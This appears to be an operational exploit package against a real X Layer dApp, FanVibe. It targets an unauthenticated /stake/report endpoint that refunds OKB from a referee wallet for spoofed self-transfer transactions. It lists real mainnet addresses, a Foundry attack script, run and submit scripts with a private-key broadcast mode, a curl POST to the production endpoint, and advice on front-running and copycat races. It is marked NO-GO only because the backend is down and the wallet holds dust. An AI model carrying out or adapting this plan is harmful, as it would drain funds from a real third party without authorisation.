# EX-348 broadcast package — FanVibe `/stake/report` refund spoof (X Layer)

> **Verdict: NO-GO (category `no_go`).** The source defect is real — unauthenticated
> `POST /stake/report` calls `reportStakeTx`, which never verifies `tx.to == referee` or
> `receipt.status`, and an unknown fixture routes to `refundRejectedStake` paying native
> OKB from the backend referee wallet to `tx.from` — but the production Railway backend
> (`https://xcup-fanvibe-production.up.railway.app`) returns **HTTP 404 Application not
> found** on every endpoint (checked 2026-12-30), and the referee fallback EOA
> `0x789e6fcb4f3061b918991f670b9906c9c8e0723a` holds only **0.000646976577595878 OKB
> (~$0.056)**. That is below the $5 threshold and below any ETH→X Layer funding/bridge
> cost. **Do not broadcast.**

## Addresses (X Layer mainnet, chain ID 196, pinned block 79833659)

| Role | Address |
|---|---|
| Referee / refund EOA (no code) | `0x789e6fcb4f3061b918991f670b9906c9c8e0723a` |
| FVB token (Eulr launchpad) | `0x35a676Ca9347499f97819813a38ED14e6a7C5e3F` |
| Eulr factory proxy | `0xBf2334d853D1239B093934c2BCB7a78869d1F287` |
| Eulr hook proxy | `0xA21240dADA683d2563034C4F43D080b488b07dDD` |
| FanVibe MatchdayHook | `0x4B6612ca209f07db44f8A651E4217A75106C4080` |
| FanVibe V4ProofRouter | `0x1e950c0b870b974dF997D61C3dF0A6701C489720` |
| Backend (production) | `https://xcup-fanvibe-production.up.railway.app` (HTTP 404) |

Explorer links:
- Referee: https://www.oklink.com/xlayer/address/0x789e6fcb4f3061b918991f670b9906c9c8e0723a
- FVB token: https://www.oklink.com/xlayer/address/0x35a676Ca9347499f97819813a38ED14e6a7C5e3F
- FanVibe hook: https://www.oklink.com/xlayer/address/0x4B6612ca209f07db44f8A651E4217A75106C4080
- Proof router: https://www.oklink.com/xlayer/address/0x1e950c0b870b974dF997D61C3dF0A6701C489720

## Files

- `script/EX348SelfTransfer.s.sol` — no-dependency Foundry script. Reads
  `DRY_RUN` (default 1), `ATTACK_VALUE_WEI` (default `600000000000000` = 0.0006 OKB),
  `ATTACKER_ADDRESS` and broadcast-only `PRIVATE_KEY`. Builds
  `abi.encode(bytes32("not-a-real-fixture"), uint8(0))`, emits the planned self-transfer
  and referee snapshot. Dry-run funds the attacker on a local fork and executes the
  self-transfer; broadcast mode uses `vm.startBroadcast(pk)`.
- `run.sh` — chain-id/code/balance/backend-health preflight, dry-run default,
  `--broadcast` double-gated (confirm + NO-GO acknowledgement + backend HTTP 200 + value
  leaving refund gas).
- `submit.sh` — delegates to `run.sh --broadcast` with identical gates.
- `tx.json` — unsigned example self-transfer tx with exact 64-byte calldata and value.
- `foundry.toml` — solc 0.8.24, cancun.

## Environment variables (names only)

```
RPC_URL              # required X Layer mainnet read RPC (chain id 196)
ATTACKER_ADDRESS     # optional for dry-run simulation; defaults to 0x...bEEF
ATTACK_VALUE_WEI     # optional, default 600000000000000 (0.0006 OKB)
BACKEND_URL          # optional, default https://xcup-fanvibe-production.up.railway.app
PRIVATE_KEY          # broadcast only; never set for dry-run, never commit/paste
CONFIRM_BROADCAST    # must equal YES_I_UNDERSTAND for --broadcast
ACKNOWLEDGE_NO_GO    # must equal YES_I_UNDERSTAND_DUST_NO_GO for --broadcast
BROADCAST_RPC_URL    # optional, defaults to RPC_URL
```

No key or key-bearing URL is stored in this package.

## Exact commands

From this `broadcast/` directory:

```bash
# 1. Dry-run (default; no broadcast; no PRIVATE_KEY)
export RPC_URL="https://rpc.xlayer.tech"   # or your own X Layer node
./run.sh --dry-run

# 2. Broadcast — NOT RECOMMENDED / NO-GO. Requires explicit double acknowledgement AND a
#    live backend returning HTTP 200; at the pinned state it aborts at the health gate.
export PRIVATE_KEY="<attacker-key-from-env>"
export CONFIRM_BROADCAST="YES_I_UNDERSTAND"
export ACKNOWLEDGE_NO_GO="YES_I_UNDERSTAND_DUST_NO_GO"
./run.sh --broadcast

# 3. If a future backend is live and a self-transfer landed, report it (after broadcast):
curl -s -X POST "${BACKEND_URL:-https://xcup-fanvibe-production.up.railway.app}/stake/report" \
  -H 'Content-Type: application/json' \
  -d '{"txHash":"<0x-your-self-transfer-hash>"}'
```

## Expected dry-run output (live pinned state)

```
EX-348 preflight
  chain_id=196 block=79833659 referee=0x789e...0723a nonce=102 balance_wei=646976577595878 code_bytes=0
  backend=https://xcup-fanvibe-production.up.railway.app /health HTTP=404
  NO-GO: backend 404 (or unavailable); referee OKB is dust (0.000646976577595878 OKB ~ $0.056 < $5);
  refund is off-chain asynchronous; funding cost exceeds total possible proceeds.
  mode=DRY_RUN (no broadcast). Running forge script fork simulation...
  PlannedSelfTransfer(...) / RefereeSnapshot(...)
DRY-RUN complete. No transaction broadcast. Backend remains unreachable; no refund would be sent.
```

## Preflight checks and abort conditions

1. `RPC_URL` missing or chain id ≠ 196.
2. Backend `/health` HTTP ≠ 200 (current state: HTTP 404 → broadcast abort).
3. `ATTACK_VALUE_WEI` ≤ 0 or `value + 21,000 gwei` > referee OKB balance (must leave
   refund gas; the dossier's `X = full balance` example would fail because the referee
   could not pay its own refund tx gas).
4. `--broadcast` without `PRIVATE_KEY`, `CONFIRM_BROADCAST=YES_I_UNDERSTAND`, or
   `ACKNOWLEDGE_NO_GO=YES_I_UNDERSTAND_DUST_NO_GO`.
5. `ATTACKER_ADDRESS` (if supplied) must equal the broadcast key address.
6. Referee bytecode non-zero or nonce/balance changed unexpectedly.

## Private mempool / MEV / copycat route (X Layer)

- X Layer is an OP Stack L2 with a trusted OKX sequencer and **no public mempool**; there
  is no documented Flashbots Protect / MEV Blocker / bloXroute private endpoint for X Layer.
  Submit directly to the X Layer sequencer RPC (`https://rpc.xlayer.tech` or your own node)
  and never to a public third-party relay. Ordering risk is sequencer visibility/priority.
- The real race is off-chain: `POST /stake/report` is unauthenticated; any observer who sees
  the self-transfer can call it first, but the refund is keyed by `tx.hash` and pays
  `tx.from`, so a copycat cannot redirect the refund — they can only trigger the same refund
  to the attacker. An attacker should not pre-announce the HTTP call; use unique self-transfer
  hashes if a backend ever reappears.
- Worst-case loss: gas for the self-transfer (~21,472 gas ≈ 0.00000043 OKB) plus any bridge
  fee paid to fund X Layer, with principal preserved by the self-transfer. Broadcast is
  still disabled because maximum upside is ~$0.056.

## Rollback / exit plan

The self-transfer keeps the OKB principal in the attacker address; there is no token
approval, no contract lock, and no recovery step. If a broadcast tx fails, the attacker
retains the OKB minus gas. Never reuse the treasury key; use a dedicated low-balance
attacker EOA. Funds are repatriable back to Ethereum only via the official X Layer bridge
(or OKX withdrawal), whose fixed gas/minimum exceeds the ~$0.056 ceiling.
